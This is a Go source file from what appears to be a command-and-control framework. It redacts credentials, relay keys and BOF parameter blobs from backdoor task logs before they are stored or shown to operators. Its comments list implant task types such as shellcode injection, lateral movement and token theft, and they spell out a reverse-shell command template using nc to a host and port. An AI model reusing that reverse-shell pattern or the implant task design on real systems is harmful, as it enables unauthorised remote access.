// Package taskredact 负责任务内容里的凭据脱敏。
//
// 任务内容格式由 master 拼装、后门解析（见 CLAUDE.md「任务类型与内容格式」）。
// 其中 0xA5/0xA6/0xA8 带文件节点的一次性拉取凭据、0xA3/0xB4 带注入凭据与
// 数据面路由、0xB3 带会话密钥、0xB5 带转发 key——这些字段绝不能出现在任何
// 明文副本里。0xA8 还带一段可能很大的参数正文（BOF 的 base64 参数包），
// 落库副本同样 MUST NOT 保留正文，只保留其字节数。
//
// 两处消费：
//   - StripCredentials 用于持久化副本（监听器节点的任务日志）。原文只在内存
//     队列里，后门取任务走队列，不从库里读回内容执行。
//   - ForDisplay 用于展示副本（控制台与 MCP 的任务日志）。它作用在已脱敏的
//     内容上，结果与脱敏前一致。
//
// 两道关卡都是 fail-closed：内容格式与预期不符时宁可只显示固定文案，也不
// 回显原文——原文里通常带着凭据。
package taskredact

import (
	"encoding/base64"
	"regexp"
	"strconv"
	"strings"
)

// Mask 是凭据段被替换后的占位串。
const Mask = "***"

// ingressCredentialPattern 匹配命令串里内嵌的反弹接入凭据。
//
// 反弹命令的形态是 `printf 'XVB1 <token>\n'; nc <host> <port>`——凭据以
// 首行形式内嵌在 0xA1 的命令串里。与其它任务类型按段位替换不同，
// 这里要在自由文本里定位凭据并替换。
//
// 匹配范围刻意保守：只认 `XVB1 ` 前缀加一段十六进制，前缀后必须有
// 非十六进制字符收尾（避免把更长的串误当成凭据的一部分）。
var ingressCredentialPattern = regexp.MustCompile(`XVB1 [0-9a-fA-F]+`)

// 参数正文占位符的固定文案。沿用展示层原有格式，落库副本与展示结果因此
// 逐字一致；base64 字符集不含中文，真实参数不可能与占位符撞形。
const (
	bofParamMaskPrefix = "<已隐藏 "
	bofParamMaskSuffix = " 字节>"
)

// StripCredentials 把任务内容里的凭据段替换成 ***，其余结构原样保留。
//
// 只做段位替换、不改内容长度语义：展示层据此取用的段位（落地文件名、目标路径、
// PID、转发目标等）都不含凭据，替换后摘要与展示保持不变。
//
// 0xA8 走专用路径：除凭据段外，参数正文也换成字节数占位——参数正文可达数 MB，
// 留在落库副本里等于把节点的库文件读取权限变成参数正文的读取权限。
//
// 0xB5 走专用路径：前两段分别是控制 WS 地址与 16 位转发 key，两段都要掩码；
// 第 3–6 段（目标/转发 ID/模式/传输方式）保留。
func StripCredentials(taskType, content string) string {
	if taskType == "0xA8" {
		return stripPluginContent(content)
	}
	if taskType == "0xB5" {
		return stripForwardContent(content)
	}
	if taskType == "0xB6" {
		return stripLateralContent(content)
	}
	if taskType == "0xB8" {
		return stripLateralExecContent(content)
	}
	if taskType == "0xB9" {
		return stripTokenContent(content)
	}
	if taskType == "0xA1" {
		// 命令串里内嵌的反弹接入凭据：按形态匹配替换。
		return stripIngressCredential(content)
	}
	idx, ok := credentialIndex(taskType)
	if !ok {
		return content
	}
	parts := strings.Split(content, "|")
	if idx >= len(parts) {
		return content
	}
	parts[idx] = Mask
	return strings.Join(parts, "|")
}

// credentialIndex 返回该任务类型里凭据所在的段位下标。
//
// 段位口径与 CLAUDE.md 的任务内容格式一致：0xA5/0xA6 是第 2 段，
// 0xA3/0xB4 是第 3 段，0xB3 是第 2 段。0xB5 有两个凭据段（ws 地址 + key），
// 走 stripForwardContent 专用路径，不在此表里。
func credentialIndex(taskType string) (int, bool) {
	switch taskType {
	case "0xA5", "0xA6", "0xB3":
		return 1, true
	case "0xA3", "0xB4":
		return 2, true
	}
	return 0, false
}

// ForDisplay 返回可以展示给操作员的任务内容：凭据类字段一律不回显。
//
//   - 0xB4/0xA3：只保留 PID，路由/凭据/sha256 不回显
//   - 0xA5/0xA6/0xB3：凭据或会话密钥段替换为 ***
//   - 0xB5：控制 ws 地址与转发 key 段替换为 ***
//   - 0xA8：临时拉取凭据替换为 ***，BOF 参数正文换成字节数占位
//
// 内容格式与预期不符时返回固定文案，不回显原文：格式异常的内容不可控，
// 而原文里通常带着凭据。
func ForDisplay(taskType, content string) string {
	if taskType == "0xA1" {
		// 命令串里内嵌的反弹接入凭据：按形态匹配替换。
		// ForDisplay 作用在已脱敏的内容上，结果与落库副本一致。
		return stripIngressCredential(content)
	}
	switch taskType {
	case "0xB4":
		parts := strings.SplitN(content, "|", 5)
		if len(parts) == 5 {
			return "PID " + parts[3]
		}
		return "注入 Shellcode"
	case "0xA3":
		parts := strings.SplitN(content, "|", 5)
		if len(parts) == 5 {
			return "PID " + parts[3]
		}
		return "进程克隆"
	case "0xA5":
		parts := strings.SplitN(content, "|", 4)
		if len(parts) == 4 {
			parts[1] = Mask
			return strings.Join(parts, "|")
		}
		return "投递文件（内容格式异常）"
	case "0xA6":
		parts := strings.SplitN(content, "|", 3)
		if len(parts) == 3 {
			parts[1] = Mask
			return strings.Join(parts, "|")
		}
		return "回传文件（内容格式异常）"
	case "0xB3":
		parts := strings.SplitN(content, "|", 3)
		if len(parts) == 3 {
			parts[1] = Mask
			return strings.Join(parts, "|")
		}
		return "终端会话（内容格式异常）"
	case "0xB5":
		// 控制 ws 地址与 16 位转发 key 都不回显；target、forward_id、模式与
		// 传输方式可展示。
		parts := strings.Split(content, "|")
		if len(parts) < 4 {
			return "端口转发（内容格式异常）"
		}
		return stripForwardContent(content)
	case "0xA8":
		// 0xA8 的内容格式异常时不回显原文：原文里带着凭据。
		if len(strings.SplitN(content, "|", 5)) != 5 {
			return "加载插件（内容格式异常）"
		}
		return stripPluginContent(content)
	case "0xB6":
		if len(strings.SplitN(content, "|", 4)) < 4 {
			return "横向链路（内容格式异常）"
		}
		return stripLateralContent(content)
	case "0xB7":
		return content
	case "0xB8":
		if len(strings.SplitN(content, "|", 13)) < 13 {
			return "横向投递（内容格式异常）"
		}
		return stripLateralExecContent(content)
	case "0xB9":
		return stripTokenContent(content)
	}
	return content
}

// stripLateralExecContent 是 0xB8 的脱敏：第 4 段（cred）与第 7 段
// （pull_credential）掩码，其余段（技术/目标/文件名/sha256/落点/链路）原样保留。
//
// 0xB8 内容为 `xtle1|technique|target|cred|dp_addr|pull_route|pull_credential|
// filename|sha256|remote_name|cleanup|link_id|extra`。
func stripLateralExecContent(content string) string {
	parts := strings.Split(content, "|")
	if len(parts) < 13 {
		// 格式异常：宁可只留掩码，也不回显可能带口令的原文。
		return Mask
	}
	parts[3] = Mask
	parts[6] = Mask
	return strings.Join(parts, "|")
}

// stripForwardContent 是 0xB5 的脱敏：前两段（控制 ws 地址、16 位转发 key）
// 掩码，第 3–6 段保留。
//
// 0xB5 内容有两种形态：
//   - 四段（存量）：`ws|key|target|forward_id`
//   - 六段（本轮起）：`ws|key|target 或 -|forward_id|mode|transport`
//
// 两种形态都按同一口径掩码前两段、原样保留其余段；第 5/6 段是枚举值，
// 不构成敏感信息。段数不足两段时 fail-closed，整体只留掩码。
func stripForwardContent(content string) string {
	parts := strings.Split(content, "|")
	if len(parts) < 2 {
		return Mask
	}
	parts[0] = Mask
	parts[1] = Mask
	return strings.Join(parts, "|")
}

// stripTokenContent 是 0xB9 的脱敏：make 子动作的口令段（第 3 段）掩码，
// 其余子动作（steal/revert/status）不含秘密，原样保留。
func stripTokenContent(content string) string {
	parts := strings.SplitN(content, "|", 4)
	if len(parts) >= 3 && parts[0] == "make" {
		parts[2] = Mask
		return strings.Join(parts, "|")
	}
	return content
}

// stripLateralContent 是 0xB6 的脱敏：ws 形式的第 4 段是 relay_key。
//
// 0xB6 内容为 `xtl1|ws|url|relay_key|link_id|transport|direction|addr|...`
// 或 `xtl1|stream|link_id|...`；只有 ws 形式带密钥，stream 形式原样保留。
func stripLateralContent(content string) string {
	parts := strings.SplitN(content, "|", 10)
	if len(parts) >= 4 && parts[1] == "ws" {
		parts[3] = Mask
	}
	return strings.Join(parts, "|")
}

// stripPluginContent 是 0xA8 的脱敏：掩掉凭据段，并把 BOF 的参数正文换成
// 字节数占位。
//
// 0xA8 的内容是「数据面地址|临时拉取凭据|文件类型|执行方式|参数」，参数段在
// 最末且可能含分隔符，因此按前 4 段切分、余下全部归入参数段。
//
// 落库副本与展示结果共用这一份实现：两道关卡口径必然一致，脱敏幂等
// （对已是占位符的参数不再二次处理）。
//
// 非 BOF 插件的参数是操作员自己写的参数字符串（短、可读、无敏感内容），
// 摘要需要展示它，因此只摘 BOF 的参数正文。
func stripPluginContent(content string) string {
	parts := strings.SplitN(content, "|", 5)
	if len(parts) < 2 {
		// 连凭据段都没有：无可摘的凭据，原样返回。
		return content
	}
	parts[1] = Mask
	if len(parts) == 5 && strings.EqualFold(parts[2], "bof") {
		parts[4] = bofParamMask(parts[4])
	}
	return strings.Join(parts, "|")
}

// bofParamMask 返回参数正文的占位形式：只保留字节数，不保留正文。
//
// 已经是占位符的原样返回（脱敏幂等），否则按 base64 解码后的字节数生成。
func bofParamMask(param string) string {
	if param == "" {
		return param
	}
	if _, ok := parseBOFParamMask(param); ok {
		return param
	}
	return bofParamMaskPrefix + strconv.Itoa(BOFParamBytes(param)) + bofParamMaskSuffix
}

// parseBOFParamMask 解析参数正文占位符，取回其中的字节数。
func parseBOFParamMask(param string) (int, bool) {
	if !strings.HasPrefix(param, bofParamMaskPrefix) || !strings.HasSuffix(param, bofParamMaskSuffix) {
		return 0, false
	}
	num := strings.TrimSuffix(strings.TrimPrefix(param, bofParamMaskPrefix), bofParamMaskSuffix)
	n, err := strconv.Atoi(num)
	if err != nil || n < 0 {
		return 0, false
	}
	return n, true
}

// BOFParamBytes 返回 base64 参数解码后的字节数。
//
// 占位符（已脱敏的形态）优先按其中的数字返回，这样落库副本与展示结果里的
// 字节数始终与原文一致；否则按 base64 解码，非法 base64 用近似值。
func BOFParamBytes(encoded string) int {
	if n, ok := parseBOFParamMask(encoded); ok {
		return n
	}
	if encoded == "" {
		return 0
	}
	if b, err := base64.StdEncoding.DecodeString(encoded); err == nil {
		return len(b)
	}
	return base64.StdEncoding.DecodedLen(len(encoded))
}

// stripIngressCredential 把命令串里内嵌的反弹接入凭据替换成 ***。
//
// 反弹命令的形态是 `printf 'XVB1 <token>\n'; nc <host> <port>`：凭据以
// 首行形式内嵌在 0xA1 的自由命令串里，与其它任务类型的「按段位替换」
// 是两回事——命令串的分段由 shell 语法决定，没有固定段位。
//
// 替换只动凭据本身，命令的其余部分（地址、端口、shell 包装）原样保留：
// 操作员仍能看出这条命令做了什么，只是拿不到凭据。
func stripIngressCredential(content string) string {
	if content == "" {
		return content
	}
	return ingressCredentialPattern.ReplaceAllString(content, "XVB1 "+Mask)
}
